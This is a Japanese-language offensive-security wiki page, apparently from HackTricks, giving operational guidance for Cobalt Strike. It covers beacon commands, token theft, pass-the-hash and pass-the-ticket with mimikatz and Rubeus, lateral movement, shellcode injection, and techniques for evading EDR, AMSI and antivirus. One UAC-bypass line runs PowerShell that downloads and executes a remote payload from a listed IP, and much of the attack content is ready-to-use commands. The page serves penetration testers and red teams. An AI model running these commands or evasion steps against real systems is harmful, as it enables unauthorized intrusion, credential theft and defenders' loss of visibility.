# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>リスナー

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 リスナー

`Cobalt Strike -> Listeners -> Add/Edit` で、リッスンする場所、使用するビーコンの種類（http、dns、smb...）などを選択できます。

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>ピアツーピアリスナー

これらのリスナーのビーコンは、C2 と直接通信する必要はなく、他のビーコンを通じて通信できます。

`Cobalt Strike -> Listeners -> Add/Edit` で、TCP または SMB ビーコンを選択します。

* **TCP ビーコンは、選択したポートにリスナーを設定します**。TCP ビーコンに接続するには、別のビーコンから `connect <ip> <port>` コマンドを使用します。
* **SMB ビーコンは、選択した名前のパイプ名でリッスンします**。SMB ビーコンに接続するには、`link [target] [pipe]` コマンドを使用します。

### <span class="translation-source-anchor" id="generate--host-payloads"></span>ペイロードの生成とホスト

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>ファイル形式のペイロードを生成

`Attacks -> Packages ->`

* HTA ファイル用の **`HTMLApplication`**
* マクロ付きの Office ドキュメント用の **`MS Office Macro`**
* .exe、.dll、またはサービス用 .exe 用の **`Windows Executable`**
* **stageless** な .exe、.dll、またはサービス用 .exe 用の **`Windows Executable (S)`**（staged より stageless のほうが望ましく、IoC が少なくなります）

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>ペイロードの生成とホスト

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` を実行すると、bitsadmin、exe、powershell、python などの形式で、Cobalt Strike からビーコンをダウンロードするスクリプトまたは実行ファイルが生成されます。

#### <span class="translation-source-anchor" id="host-payloads"></span>ペイロードのホスト

ホストしたいファイルがすでにある場合は、`Attacks -> Web Drive-by -> Host File` に移動し、ホストするファイルと Web サーバーの設定を選択します。

### <span class="translation-source-anchor" id="beacon-options"></span>ビーコンのオプション

<details>
<summary>ビーコンのオプションとコマンド</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>カスタムインプラント / Linux Beacon

- カスタムエージェントに必要なのは、Cobalt Strike Team Server の HTTP/S プロトコル（デフォルトの Malleable C2 プロファイル）を使って登録・チェックインし、タスクを受信することだけです。タスク実行と出力に Cobalt Strike の UI を再利用するには、プロファイルで定義されている URI、ヘッダー、メタデータ暗号化を同様に実装します。<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script（例: `CustomBeacon.cna`）で、Windows 以外の Beacon のペイロード生成をラップすれば、オペレーターはリスナーを選択し、GUI から直接 ELF ペイロードを生成できます。
- Team Server に公開する Linux のタスクハンドラーの例: `sleep`、`cd`、`pwd`、`shell`（任意のコマンドを実行）、`ls`、`upload`、`download`、`exit`。これらは Team Server が想定するタスク ID に対応させる必要があり、適切な形式で出力を返すようサーバー側で実装しなければなりません。
- Linux での BOF サポートは、[TrustedSec の ELFLoader](https://github.com/trustedsec/ELFLoader)（Outflank 形式の BOF もサポート）を使って Beacon Object File をプロセス内にロードすることで追加できます。これにより、新しいプロセスを生成せず、インプラントのコンテキストと権限内でモジュール式のポストエクスプロイテーションを実行できます。<sup>[[2]](#references)[[3]](#references)</sup>
  Linux のローダー形式とプロセス境界に関する注意点、および別の BOF タスク実行例については、[Linux の BOF ローダー形式とプロセス境界](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries)を参照してください。
- カスタム Beacon に SOCKS ハンドラーを組み込み、Windows Beacon と同等のピボット機能を維持します。オペレーターが `socks <port>` を実行したら、インプラントはローカルプロキシを開き、侵害した Linux ホストを経由してオペレーターのツールを内部ネットワークへルーティングします。

## Opsec

### Execute-Assembly

**`execute-assembly`** は、リモートプロセスインジェクションを使って**犠牲プロセス**内でプログラムを実行します。プロセス内にインジェクションするには、すべての EDR が監視している特定の Win API を使用するため、非常に目立つ動作です。ただし、同じプロセス内に何かをロードするために使えるカスタムツールもあります。

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Cobalt Strike では BOF（Beacon Object Files）も使用できます: [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor Script の `https://github.com/outflanknl/HelpColor` は、Cobalt Strike に `helpx` コマンドを追加します。このコマンドは、BOF であれば緑、Frok&Run などであれば黄色、ProcessExecution、インジェクションなどであれば赤で、各コマンドに色を付けます。どのコマンドがよりステルス性に優れているかを把握するのに役立ちます。

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>モダンなプロセス内ポストエクスプロイテーション

最近のバージョンでは、従来の COFF BOF では制約が大きすぎる場合に、次の 2 つの代替手段が追加されています。

- **Beacon Interpreter** は Team Server 上で C を中間バイトコードにコンパイルし、Beacon に組み込まれた VM で実行します。バイトコードはネイティブ実行コードではなくデータとして保持されるため、BOF のロードに通常必要となる、実行可能メモリの追加割り当てや RW から RX へのアクセス許可の変更を回避できます。スクリプトでは Beacon API をインポートし、BOF 形式の Dynamic Function Resolution（DFR）プロトタイプを宣言できます。
- **BOF-PE** は完全な EXE または DLL を現在の Beacon にロードします。この形式は、Beacon API を利用しながら、通常の PE インポート、例外処理、より高度な C++、外部ライブラリをサポートします。小規模な COFF BOF よりも大がかりなため、追加のランタイムが必要な場合に限って使用してください。

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

これらの仕組みはローダー関連のシグナルを減らしますが、スクリプトのアクションや Windows API 呼び出しによって生成されるテレメトリは減らしません。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>ユーザーとして振る舞う

`Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` のようなイベントを確認できます。

- Security EID 4624 - 通常の稼働時間を把握するため、すべての対話型ログオンを確認します。
- System EID 12,13 - シャットダウン／起動／スリープの頻度を確認します。
- Security EID 4624/4625 - 受信した有効／無効な NTLM の試行を確認します。
- Security EID 4648 - このイベントは、プレーンテキストの認証情報を使ってログオンしたときに作成されます。プロセスがこのイベントを生成した場合、そのバイナリには、設定ファイルまたはコード内に認証情報が平文で含まれている可能性があります。

Cobalt Strike から `jump` を使う場合は、新しいプロセスをより正規のものに見せるため、`wmi_msbuild` メソッドを使うのが望ましいです。

### <span class="translation-source-anchor" id="use-computer-accounts"></span>コンピューターアカウントを使う

防御担当者は、ユーザーによる不審な動作を確認する一方で、**監視対象からサービスアカウントや `*$` のようなコンピューターアカウントを除外する**ことがよくあります。これらのアカウントを使って、横方向の移動や権限昇格を実行できます。

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>ステージレスペイロードを使う

ステージレスペイロードは、C2 サーバーから第 2 ステージをダウンロードする必要がないため、ステージ付きペイロードよりもノイズが少なくなります。つまり、最初の接続後にネットワークトラフィックが発生しないため、ネットワークベースの防御によって検出される可能性が低くなります。

### <span class="translation-source-anchor" id="tokens--token-store"></span>トークンとトークンストア

トークンを盗んだり生成したりする際は注意してください。EDR がスレッドトークンを列挙し、**別のユーザーや SYSTEM に属するトークン**がプロセス内にあることを検出する可能性があります。

これにより、トークンを**ビーコンごとに**保存できるため、同じトークンを何度も盗む必要がなくなります。これは、横方向の移動や、盗んだトークンを複数回使う必要がある場合に役立ちます。

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

横方向に移動する際は、通常、新しいトークンを生成したり Pass the Hash 攻撃を実行したりするよりも、**トークンを盗む方が望ましい**です。

### <span class="translation-source-anchor" id="guardrails"></span>ガードレール

Cobalt Strike には、**Guardrails** と呼ばれる機能があり、防御担当者に検出される可能性のある特定のコマンドやアクションの使用を防ぐのに役立ちます。Guardrails は、横方向の移動や権限昇格でよく使われる `make_token`、`jump`、`remote-exec` などの特定のコマンドをブロックするように設定できます。

また、リポジトリ [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) にも、ペイロードを実行する前に検討できるチェックやアイデアがいくつか含まれています。

### <span class="translation-source-anchor" id="tickets-encryption"></span>チケットの暗号化

AD では、チケットの暗号化に注意してください。一部のツールは既定で Kerberos チケットに RC4 暗号化を使用しますが、これは AES 暗号化より安全性が低く、最新の環境では既定で AES が使われます。弱い暗号化アルゴリズムを監視している防御担当者に検出される可能性があります。

### <span class="translation-source-anchor" id="avoid-defaults"></span>既定値を避ける

Cobalt Strike を使う場合、既定では SMB パイプ名は `msagent_####` と `"status_####` になります。これらの名前を変更してください。Cobal Strike で次のコマンドを実行すると、既存のパイプ名を確認できます。`ls \\.\pipe\`

また、SSH セッションでは `\\.\pipe\postex_ssh_####` という名前のパイプが作成されます。`set ssh_pipename "<new_name>";` を使って変更してください。

さらに、post-exploitation 攻撃では、パイプ `\\.\pipe\postex_####` を `set pipename "<new_name>"` で変更できます。

Cobalt Strike のプロファイルでは、次のような設定も変更できます。

- `rwx` の使用を避ける
- `process-inject {...}` ブロック内で、プロセスインジェクションの動作（使用する API）を設定する
- `post-ex {…}` ブロック内で、「fork and run」の動作を設定する
- スリープ時間
- メモリにロードするバイナリの最大サイズ
- `stage {...}` ブロックで、メモリフットプリントと DLL の内容を設定する
- ネットワークトラフィック

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask と BeaconGate

Sleepmask は、Beacon が休止状態にある間、Beacon と追跡対象のヒープ割り当てを変換し、タスクの実行時に元に戻します。現行リリースでは回避性の高い既定設定が提供されていますが、メモリレイアウト、割り当て、またはコールスタックの要件が異なる場合には、カスタムの Sleepmask BOF が引き続き役立ちます。4.13 以降では、既定の Sleepmask は BeaconGate 経由でプロキシされる API の戻りアドレスも偽装します。<sup>[[8]](#references)</sup>

**BeaconGate** はこの設計を `Sleep` 以外にも拡張します。選択した WinAPI 呼び出しは `FUNCTION_CALL` 構造体として表現され、Sleepmask BOF に転送されます。これにより、呼び出しの実行中に Beacon をマスクできます。プロファイルでは、グループ（`Comms`、`Core`、`Cleanup`、または `All`）全体をゲートすることも、個々の API のみを対象にすることもできます。<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

`beacon_gate` に登録されている API では、ゲートが `syscall_method` より優先されます。登録されていない API では、設定された syscall メソッドを引き続き使用できます。`beacon_gate disable` と `beacon_gate enable` は、実行時にこの機能を切り替えます。`All` をむやみに有効にしないでください。`ps` などのコマンドは `OpenProcess`/`CloseHandle` を繰り返し呼び出すため、すべての呼び出しで Beacon のマスクとマスク解除を行うと、CPU 使用率が急増する可能性があります。Sleepmask-VS は、ライブの implant を通して繰り返しテストせずにカスタムゲートをデバッグできるよう、Beacon/Sleepmask の状態を模擬したものを提供します。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>ノイズの多いプロセスインジェクション

プロセスにコードをインジェクトする処理は、通常、非常に目立ちます。これは、**通常のプロセスがこの処理を行うことはほとんどなく、また、これを行う方法が非常に限られているためです**。そのため、振る舞いベースの検知システムによって検知される可能性があります。さらに、EDR がネットワークをスキャンして、**ディスク上に存在しないコードを含むスレッド**を検知する可能性もあります（ただし、JIT を使用するブラウザーなどのプロセスでは、これはよく見られます）。例: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID と PPID の関係

新しいプロセスを起動する際は、検知を避けるため、プロセス間の**通常の親子関係を維持する**ことが重要です。svchost.exe が iexplorer.exe を実行していると不審に見えます。通常の Windows 環境では、svchost.exe は iexplorer.exe の親プロセスではないからです。

Cobalt Strike で新しい Beacon を起動すると、デフォルトでは、新しいリスナーを実行するために **`rundll32.exe`** を使用するプロセスが作成されます。これはあまりステルス性がなく、EDR に簡単に検知されます。さらに、`rundll32.exe` は引数なしで実行されるため、いっそう不審に見えます。

以下の Cobalt Strike コマンドを使うと、新しい Beacon を起動する別のプロセスを指定でき、検知されにくくなります。

```bash
spawnto x86 svchost.exe
```

プロファイルで **`spawnto_x86` and `spawnto_x64`** の設定を変更することもできます。

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>攻撃者のトラフィックをプロキシする

攻撃者は、Linuxマシンであってもツールをローカルで実行し、被害者のトラフィックをそのツールに到達させる必要が生じることがあります（例：NTLMリレー）。

さらに、pass-the-hashやpass-the-ticket攻撃を行う場合、攻撃者はハッシュまたはチケットをローカルの自身のLSASSプロセスに**追加し**、被害者マシンのLSASSプロセスを変更する代わりに、そこからピボットするほうがステルス性に優れることがあります。

ただし、**生成されるトラフィックには注意が必要です**。バックドアプロセスから、一般的でないトラフィック（Kerberosなど？）を送信してしまう可能性があるからです。その場合はブラウザプロセスにピボットできます（ただし、プロセスに自身をインジェクトしているところを発見される可能性があるため、ステルス性を保つ方法を考えてください）。

### <span class="translation-source-anchor" id="avoiding-avs"></span>AVの回避

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>AV/AMSI/ETWのバイパス

次のページを確認してください：


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

通常、`/opt/cobaltstrike/artifact-kit` に、Cobalt StrikeがバイナリBeaconの生成に使用するペイロードのコードと、コンパイル済みテンプレート（`/src-common` 内）があります。

生成されたバックドア（またはコンパイル済みテンプレートだけでも）に [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) を使用すると、Defenderを反応させている原因を特定できます。通常は文字列です。そのため、最終的なバイナリにその文字列が含まれないよう、バックドアを生成するコードを変更するだけで済みます。

コードを変更したら、同じディレクトリから `./build.sh` を実行し、`dist-pipe/` フォルダをWindowsクライアントの `C:\Tools\cobaltstrike\ArtifactKit` にコピーしてください。

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

攻撃的なスクリプト `dist-pipe\artifact.cna` を忘れずに読み込み、Cobalt Strike に、読み込み済みのリソースではなく、こちらが指定したディスク上のリソースを使用させてください。

#### <span class="translation-source-anchor" id="resource-kit"></span>リソースキット

ResourceKit フォルダーには、PowerShell、VBA、HTA など、Cobalt Strike のスクリプトベースのペイロード用テンプレートが含まれています。

テンプレートと [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) を使用すると、Defender（この場合は AMSI）が何を嫌がっているのかを見つけて、変更できます。

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

検出された行を変更することで、検出されないテンプレートを生成できます。

Aggressor スクリプト `ResourceKit\resources.cna` を読み込み、Cobalt Strike に、読み込み済みのリソースではなく、使用したいディスク上のリソースを使うよう指示するのを忘れないでください。

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>関数フック | Syscall

関数フックは、悪意のあるアクティビティを検出するために ERD が使用する非常に一般的な手法です。Cobalt Strike では、**`None`** 設定を使って標準の Windows API 呼び出しの代わりに **syscalls** を使用するか、**`Direct`** 設定で関数の `Nt*` バージョンを使用するか、malleable プロファイルの **`Indirect`** オプションで `Nt*` 関数を飛び越えることで、これらのフックを回避できます。システムによっては、あるオプションのほうが別のオプションよりステルス性が高い場合があります。

これはプロファイルで設定するか、コマンド **`syscall-method`** を使って設定できます。

 ただし、これによってノイズが増える可能性もあります。

Cobalt Strike が提供する関数フックの回避方法の一つは、[**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof) を使ってフックを削除することです。

[**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) または [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector) を使って、どの関数にフックが設定されているか確認することもできます。




<details>
<summary>Cobalt Strike のその他のコマンド</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Cobalt Strike Linux Beacon（カスタムインプラントPoC）](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoaderとLinux BOF](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOFテンプレート](https://github.com/outflanknl/nix_bof_template)
- [4] [Cobalt Strikeのメタデータ暗号化に関するUnit42の分析](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Cobalt Strikeの通信に関するSANS ISCの日記](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13：翻訳で迷子](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10：BeaconGateを通って](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
